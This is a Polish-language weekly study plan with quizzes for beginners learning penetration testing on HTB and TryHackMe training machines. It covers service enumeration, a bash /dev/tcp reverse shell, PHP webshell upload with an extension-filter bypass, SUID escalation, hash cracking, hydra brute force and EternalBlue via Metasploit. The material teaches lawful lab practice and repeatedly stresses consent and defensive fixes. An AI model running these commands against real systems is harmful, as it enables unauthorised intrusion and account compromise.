- Każdą usługę sprawdź pod kątem dostępu anonimowego / domyślnych haseł ZANIM zaczniesz szukać exploitów.
- `smbclient -L //IP -N` = lista udziałów bez logowania.
### Zanotuj
- Writeup Meow, Fawn, Dancing (metoda, bez flag).
- Komendy FTP i smbclient.
### Pytania
- komenda: Wylistuj udziały SMB hosta `10.10.10.5` bez podawania hasła.
  - odpowiedź: smbclient -L //10.10.10.5 -N
  - akceptuj: smbclient -N -L //10.10.10.5 || smbclient -L 10.10.10.5 -N || smbclient -N -L 10.10.10.5 || smbclient -L //10.10.10.5/ -N
  - wyjaśnienie: `-L` = lista udziałów, `-N` = bez hasła.
  - po: Blok 2
- zamknięte: Co sprawdzasz jako pierwsze na znalezionej usłudze FTP, SMB lub Telnet?
  - Dostęp anonimowy i domyślne hasła *
  - Exploity typu 0-day
  - Hasła z całej listy rockyou, po kolei
  - Wersję jądra systemu
  - wyjaśnienie: Najprostszy błąd zdarza się najczęściej. Zgadywanie haseł jest wolne i głośne.
  - po: Blok 2

## Sob: Starting Point Tier 0 do końca
cel: Kończysz Tier 0: Redis, RDP, odkrywanie katalogów WWW, MongoDB i rsync.
### Blok 1
1. **Redeemer**: Redis bez hasła. `redis-cli -h IP`, `info`, `select 0`, `keys *`, `get klucz`.
### Blok 2
1. **Explosion**: RDP. `xfreerdp /v:IP /u:Administrator` i spróbuj pustego hasła.
2. **Preignition**: odkrywanie katalogów. `gobuster dir -u http://IP -w /usr/share/wordlists/dirb/common.txt` albo `ffuf -u http://IP/FUZZ -w ...`. Znajdź panel admina i domyślne hasło.
### Blok 3
1. **Mongod**: MongoDB bez uwierzytelniania (`mongosh` albo `mongo --host IP`): `show dbs`, `use baza`, `show collections`, `db.kolekcja.find()`.
2. **Synced**: rsync. `rsync --list-only IP::`, potem pobierz plik z udziału.
### Blok 4
1. Zrób tabelę: usługa → domyślny port → narzędzie klienta → co sprawdzić najpierw.
2. Writeup Tier 0 w publicznym repo (wolno — to darmowe maszyny szkoleniowe, ale nie wklejaj flag).
### Źródła
- lab: HTB Starting Point | https://app.hackthebox.com/starting-point
- narzędzie: SecLists — listy słów | https://github.com/danielmiessler/SecLists
- docs: HackTricks — Pentesting Redis | https://book.hacktricks.wiki/en/network-services-pentesting/6379-pentesting-redis.html
### Zapamiętaj
- Bazy danych i cache (Redis, MongoDB) wystawione do sieci bez hasła = wyciek danych.
- Odkrywanie katalogów (gobuster/ffuf) to obowiązkowy krok przy każdej stronie.
### Zanotuj
- Tabela usług z bloku 4.
### Pytania
- zamknięte: Skan znajduje port 6379 otwarty do internetu. Co to i dlaczego jest groźne?
  - Redis — często bez hasła, czyli dane do odczytu i zapisu *
  - RDP — zdalny pulpit bez szyfrowania
  - MongoDB — zawsze wymaga hasła, więc ryzyko jest niewielkie
  - rsync — tylko kopie zapasowe
  - wyjaśnienie: Redis = 6379, MongoDB = 27017, rsync = 873, RDP = 3389. Baza bez hasła wystawiona do sieci to wyciek.
  - po: Blok 1
- komenda: Znajdź katalogi na `http://10.10.10.5` gobusterem, używając listy `/usr/share/wordlists/dirb/common.txt`.
  - odpowiedź: gobuster dir -u http://10.10.10.5 -w /usr/share/wordlists/dirb/common.txt
  - akceptuj: gobuster dir -w /usr/share/wordlists/dirb/common.txt -u http://10.10.10.5 || gobuster dir -u http://10.10.10.5/ -w /usr/share/wordlists/dirb/common.txt
  - wyjaśnienie: `dir` = tryb katalogów, `-u` = adres, `-w` = lista słów.
  - po: Blok 2

# Tydzień 8: Pierwsze maszyny
pojęcia: metodologia (rekonesans, enumeracja, dostęp, eskalacja), reverse shell, bind shell, stabilizacja powłoki, upload webshella, łamanie hashy (john, hashcat), hydra, writeup
film: IppSec — jak myśleć przy łatwych maszynach | https://www.youtube.com/results?search_query=ippsec+easy+box+methodology
projekt: Pierwsze 3 pełne writeupy maszyn (blog albo repo) + szablon writeupu w vaulcie

## Pon: Metodologia i reverse shell
cel: Znasz etapy testu maszyny i potrafisz uzyskać oraz ustabilizować reverse shell.
### Blok 1
1. Rozpisz w notatce metodologię: rekonesans (nmap) → enumeracja (każda usługa) → dostęp początkowy (exploit/hasło) → eskalacja → flagi → writeup.
2. Reverse shell vs bind shell: kto do kogo się łączy i dlaczego firewall częściej przepuszcza reverse.
3. Przećwicz lokalnie: terminal 1 `nc -lvnp 4444`, terminal 2 `bash -c 'bash -i >& /dev/tcp/127.0.0.1/4444 0>&1'`.
### Blok 2
1. Stabilizacja: w złapanej powłoce `python3 -c 'import pty; pty.spawn("/bin/bash")'`, `Ctrl+Z`, `stty raw -echo; fg`, `export TERM=xterm`.
2. Otwórz [revshells.com](https://www.revshells.com) i zobacz warianty (bash, python, php, nc). Zanotuj 3.
3. Przeczytaj w HackTricks stronę o pełnych TTY (link w źródłach).
### Źródła
- narzędzie: revshells.com | https://www.revshells.com
- docs: HackTricks — Full TTYs | https://book.hacktricks.wiki/en/generic-hacking/reverse-shells/full-ttys.html
- lab: TryHackMe — What the Shell? | https://tryhackme.com/room/introtoshells
### Zapamiętaj
- Reverse shell: cel łączy się do Ciebie (Ty nasłuchujesz `nc -lvnp`).
- Bez stabilizacji Ctrl+C zabije powłokę, a sudo i edytory nie zadziałają.
### Zanotuj
- Metodologia w 6 krokach i 3 warianty reverse shella.
### Pytania
- zamknięte: Dlaczego częściej używa się reverse shella niż bind shella?
  - Zapory zwykle przepuszczają ruch wychodzący, a blokują przychodzący *
  - Reverse shell jest zawsze szyfrowany, a bind shell wysyła tekst jawny
  - Bind shell działa tylko na Windowsie, a serwery to zwykle Linux
  - Reverse shell od razu daje roota
  - wyjaśnienie: W reverse shellu cel łączy się do Ciebie. Bind shell wymaga, żeby zapora wpuściła Cię na nowy port.
  - po: Blok 1
- otwarte: Po co stabilizuje się złapaną powłokę?
  - odpowiedź: Żeby działały Ctrl+C, strzałki, Tab, `sudo` i edytory, i żeby Ctrl+C nie zabił połączenia. Zwykle: `pty.spawn` w Pythonie, Ctrl+Z, `stty raw -echo; fg`, `export TERM=xterm`.
  - po: Blok 2

## Wt: Vulnversity — upload i SUID
cel: Przechodzisz całą maszynę: skan, katalogi, obejście filtra uploadu, reverse shell, eskalacja przez SUID.
### Blok 1
1. Pokój [Vulnversity](https://tryhackme.com/room/vulnversity) (darmowy). Uruchom swój `recon.sh` na IP maszyny.
2. Odkryj katalogi gobusterem i znajdź formularz uploadu.
3. Sprawdź, jakie rozszerzenia są blokowane. Użyj Burpa albo ręcznie sprawdź `.php`, `.php3`, `.phtml`.
### Blok 2
1. Wgraj reverse shell PHP (`/usr/share/webshells/php/php-reverse-shell.php`, zmień IP i port) z dozwolonym rozszerzeniem i wywołaj go.
2. Eskalacja: `find / -perm -4000 2>/dev/null` → `systemctl` ma SUID → [GTFOBins: systemctl](https://gtfobins.org/gtfobins/systemctl/).
3. Zapisz cały łańcuch w writeupie.
### Źródła
- lab: TryHackMe — Vulnversity | https://tryhackme.com/room/vulnversity
- narzędzie: GTFOBins — systemctl | https://gtfobins.org/gtfobins/systemctl/
- film: Vulnversity walkthrough (po samodzielnej próbie) | https://www.youtube.com/results?search_query=tryhackme+vulnversity+walkthrough
### Zapamiętaj
- Czarna lista rozszerzeń prawie zawsze ma dziurę (.phtml, .php5).
- Pierwsza rzecz po wejściu: `id`, `sudo -l`, SUID, cron.
### Zanotuj
- Łańcuch ataku Vulnversity w 5 punktach.
### Pytania
- zamknięte: Formularz blokuje pliki `.php`. Co próbujesz najpierw?
  - Innych rozszerzeń wykonywanych przez PHP, np. `.phtml`, `.php5` *
  - Wgrania pliku większego niż 1 GB
  - Zmiany hasła administratora
  - Skanu UDP
  - wyjaśnienie: Czarna lista prawie zawsze coś pomija. Bezpieczna jest lista dozwolonych rozszerzeń.
  - po: Blok 1
- zamknięte: `systemctl` ma ustawiony SUID roota. Dlaczego to droga do roota?
  - Możesz dodać własną usługę, a jej polecenie wykona się jako root *
  - `systemctl` pokazuje w logach hash hasła roota, który da się złamać
  - SUID wyłącza zaporę i odsłania usługi dostępne tylko lokalnie
  - `systemctl` zawsze pyta tylko o hasło użytkownika
  - wyjaśnienie: GTFOBins opisuje takie programy: normalne narzędzie, które z SUID pozwala wykonać cudze polecenie.
  - po: Blok 2

## Śr: Szablon notatek i łamanie hashy
cel: Masz szablon writeupu i umiesz łamać hashe johnem i hashcatem.
### Blok 1
1. W Cyber Quest utwórz notatkę z szablonu „Writeup” i dostosuj sekcje: Info, Rekonesans, Enumeracja, Dostęp, Eskalacja, Lekcje, Naprawa.
2. Rozszerz `recon.sh`, żeby kopiował ten szablon do katalogu maszyny.
### Blok 2
1. Rozpoznaj typ hasha narzędziem `hashid` albo `hash-identifier`. MD5 ma 32 znaki hex, SHA1 40, bcrypt zaczyna się od `$2`.
2. Łamanie słownikiem: `john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt`. Na Kali rozpakuj listę: `sudo gunzip /usr/share/wordlists/rockyou.txt.gz`.
3. To samo w hashcat: `hashcat -m 0 hash.txt rockyou.txt` (`-m 0` = MD5; numery trybów są w dokumentacji hashcat).
4. Wniosek obronny: dlatego hasła przechowuje się z solą i wolnym algorytmem (bcrypt, argon2), a nie jako MD5.
### Źródła
- narzędzie: John the Ripper | https://www.openwall.com/john/
- docs: Hashcat — tryby i przykłady | https://hashcat.net/wiki/doku.php?id=example_hashes
- lab: TryHackMe — Crack the Hash (darmowy) | https://tryhackme.com/room/crackthehash
### Zapamiętaj
- Najpierw rozpoznaj typ hasha, potem dobierz tryb; zły format = zero wyników.
- Hashe liczone szybko (MD5, SHA1) padają na słownik rockyou w sekundy — stąd wymóg soli i wolnych funkcji.
### Zanotuj
- Tabela: typ hasha → długość/prefiks → tryb john/hashcat.
- Twój szablon writeupu.
### Pytania
- zamknięte: Hash zaczyna się od `$2b$12$`. Co to za algorytm i co to znaczy dla łamania?
  - bcrypt — celowo wolny, słownik potrwa bardzo długo *
  - MD5 — szybki, słownik skończy się w kilka sekund
  - SHA-256 — nie da się złamać, nawet gdy hasło jest w słowniku
  - NTLM — hash Windowsa
  - wyjaśnienie: `$2a$`/`$2b$` = bcrypt, a 12 to koszt (2^12 rund). Wolny hash + sól to właściwy sposób trzymania haseł.
  - po: Blok 2
- zadanie: Ile znaków szesnastkowych ma hash MD5?
  - odpowiedź: 32
  - format: sama liczba
  - wyjaśnienie: MD5 = 128 bitów = 32 znaki hex. SHA-1 ma 40, SHA-256 ma 64.
  - po: Blok 2

## Czw: Blue — znany podatny serwis i słabe hasła
cel: Przechodzisz maszynę przez publicznie znaną lukę w usłudze i zgadywanie haseł narzędziem hydra.
### Blok 1
1. Pokój [Blue](https://tryhackme.com/room/blue) (darmowy): `recon.sh`, potem `nmap --script smb-vuln* -p445 IP`. Znajdziesz znaną podatność SMB (MS17-010).
2. Zrozum ideę: nieaktualna usługa z publiczną luką = gotowy exploit. Dlatego aktualizacje są pierwszą linią obrony.
### Blok 2
1. W Metasploit: `msfconsole`, `search ms17-010`, wybierz moduł, ustaw `RHOSTS`, `run`. Przeczytaj, co robi każdy krok — nie klikaj na ślepo.
2. Osobne ćwiczenie z hydrą na usłudze, którą wolno testować (np. maszyna z pokoju, nie cudzy serwer): `hydra -l użytkownik -P rockyou.txt IP ssh -t 4`.
3. Zapisz regułę: narzędzia do zgadywania haseł uruchamiasz wyłącznie na celach z wyraźną zgodą (laby, własne maszyny).
### Źródła
- lab: TryHackMe — Blue | https://tryhackme.com/room/blue
- docs: Metasploit Unleashed (darmowy kurs) | https://www.offsec.com/metasploit-unleashed/
- docs: HackTricks — Pentesting SMB | https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-smb/index.html
### Zapamiętaj
- Nieaktualna usługa z publicznym CVE to najprostsza droga wejścia — i najłatwiejsza do załatania.
- Zgadywanie haseł jest głośne i legalne tylko za zgodą właściciela systemu.
### Zanotuj
- Co to CVE i jak z numeru CVE dojść do opisu i łatki.
- Kroki modułu Metasploit własnymi słowami.
### Pytania
- zamknięte: Co oznacza numer CVE, np. CVE-2017-0144?
  - Publiczny identyfikator konkretnej podatności *
  - Nazwę gotowego exploita w Metasploicie
  - Ocenę ryzyka podatności w skali od 0 do 10
  - Numer łatki Microsoftu
  - wyjaśnienie: CVE nazywa lukę, CVSS ocenia jej wagę, a biuletyn MS17-010 opisuje łatkę. CVE-2017-0144 to EternalBlue z tego biuletynu.
  - po: Blok 1
- otwarte: Kiedy wolno Ci użyć hydry albo innego narzędzia do zgadywania haseł?
  - odpowiedź: Tylko na własnych systemach, w labach i tam, gdzie mam pisemną zgodę w ustalonym zakresie. Bez zgody to przestępstwo, a do tego może zablokować konta użytkowników.
  - po: Blok 2

## Sob: Trzy maszyny samodzielnie i writeupy
cel: Przechodzisz łatwe maszyny bez patrzenia w rozwiązanie i piszesz z nich pełne writeupy.
### Blok 1
1. Wybierz łatwą maszynę, np. [Pickle Rick](https://tryhackme.com/room/picklerick) albo kolejną ze Starting Point. Ustaw sobie 45 minut bez podpowiedzi.
2. Trzymaj się metodologii: skan → enumeracja każdej usługi → dostęp → `id`, `sudo -l`, SUID, cron → eskalacja.
### Blok 2
1. Dokończ maszynę. Dopiero gdy utkniesz na 20 minut, zajrzyj do filmu IppSec albo oficjalnego writeupu i zanotuj DOKŁADNIE ten krok, którego Ci brakowało.
2. Druga maszyna tą samą metodą.
### Blok 3
1. Napisz pełny writeup jednej z maszyn: info, rekonesans (z komendami), dostęp, eskalacja, czego się nauczyłem, jak to naprawić.
2. Opublikuj na blogu (GitHub Pages) albo w publicznym repo. Nie publikuj writeupów aktywnych maszyn HTB — tylko wycofane i pokoje szkoleniowe.
### Blok 4
1. Sprawdź „Umiem po tygodniu”: przejdź łatwą maszynę od rekonesansu do roota i wytłumacz na głos każdy etap.
2. Zrób przegląd całego etapu 1: uzupełnij ściągi (Linux, HTTP, nmap) i listę pojęć, które nadal są mgliste — trafią do powtórki.
### Źródła
- lab: TryHackMe — Pickle Rick | https://tryhackme.com/room/picklerick
- film: IppSec — baza filmów z maszyn | https://ippsec.rocks
- artykuł: Jak pisać dobre writeupy | https://www.youtube.com/results?search_query=how+to+write+ctf+writeup
### Zapamiętaj
- Prawdziwa nauka jest w 20 minutach „utknięcia” przed zajrzeniem do rozwiązania.
- Writeup zmusza do zrozumienia; publikowanie buduje portfolio. Nigdy nie publikuj flag i rozwiązań aktywnych maszyn.
### Zanotuj
- Lista „czego mi brakowało” z każdej maszyny — to Twój plan powtórek.
- Linki do opublikowanych writeupów (dodaj je też w zakładce Portfolio).
### Pytania
- zamknięte: Writeup której maszyny możesz opublikować?
  - Wycofanej maszyny HTB lub pokoju szkoleniowego, bez flag *
  - Aktywnej maszyny HTB, jeśli ukryjesz flagi i nazwę maszyny
  - Każdej, którą samodzielnie rozwiążesz
  - Systemu klienta po usunięciu nazwy firmy
  - wyjaśnienie: Rozwiązania aktywnych maszyn łamią regulamin HTB, a raport klienta jest poufny.
